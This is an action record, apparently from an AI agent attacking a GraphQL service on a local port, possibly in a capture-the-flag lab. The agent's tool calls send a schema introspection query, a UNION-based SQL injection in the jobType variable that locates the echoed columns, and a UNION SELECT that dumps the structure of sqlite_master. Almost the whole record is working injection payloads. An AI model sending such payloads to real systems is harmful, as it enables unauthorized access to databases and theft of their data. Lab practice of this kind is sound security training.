# Action Call Record

## Action

- Name: tool_compose
- Human Readable Thought: 获取Job类型字段定义并用标记字符串定位回显列

## Params

```json
{"@action":"tool_compose","human_readable_thought":"获取Job类型字段定义并用标记字符串定位回显列","identifier":"probe_job_fields_and_union","next_movements":[{"id":"sqli_jobtype_param","op":"doing"}],"tool_compose_payload":"[{\"call_id\":\"introspect_job_type\",\"tool_name\":\"do_http_request\",\"call_intent\":\"introspect __type(name:Job) 获取jobs返回类型的字段列表\",\"params\":{\"url\":\"http://127.0.0.1:32823/graphql/\",\"method\":\"POST\",\"content-type\":\"application/json\",\"body\":\"{\\\"query\\\":\\\"{ __type(name: \\\\\\\"Job\\\\\\\") { name fields { name type { name kind } } } }\\\"}\",\"timeout\":15,\"redirect-times\":0,\"show-request\":\"yes\"}},{\"call_id\":\"union_markers\",\"tool_name\":\"do_http_request\",\"call_intent\":\"UNION SELECT 'AAA','BBB','CCC','DDD' 查询常见字段名定位回显位置\",\"params\":{\"url\":\"http://127.0.0.1:32823/graphql/\",\"method\":\"POST\",\"content-type\":\"application/json\",\"body\":\"{\\\"query\\\":\\\"query($t: String!) { jobs(jobType: $t) { id name jobType flag } }\\\",\\\"variables\\\":{\\\"t\\\":\\\"1' UNION SELECT 'AAA','BBB','CCC','DDD'--\\\"}}\",\"timeout\":15,\"redirect-times\":0,\"show-request\":\"yes\"}},{\"call_id\":\"sqlite_master\",\"tool_name\":\"do_http_request\",\"call_intent\":\"通过UNION读取sqlite_master获取数据库结构\",\"params\":{\"url\":\"http://127.0.0.1:32823/graphql/\",\"method\":\"POST\",\"content-type\":\"application/json\",\"body\":\"{\\\"query\\\":\\\"query($t: String!) { jobs(jobType: $t) { id name jobType flag } }\\\",\\\"variables\\\":{\\\"t\\\":\\\"1' UNION SELECT name,sql,type,tbl_name FROM sqlite_master--\\\"}}\",\"timeout\":15,\"redirect-times\":0,\"show-request\":\"yes\"}}]"}
```

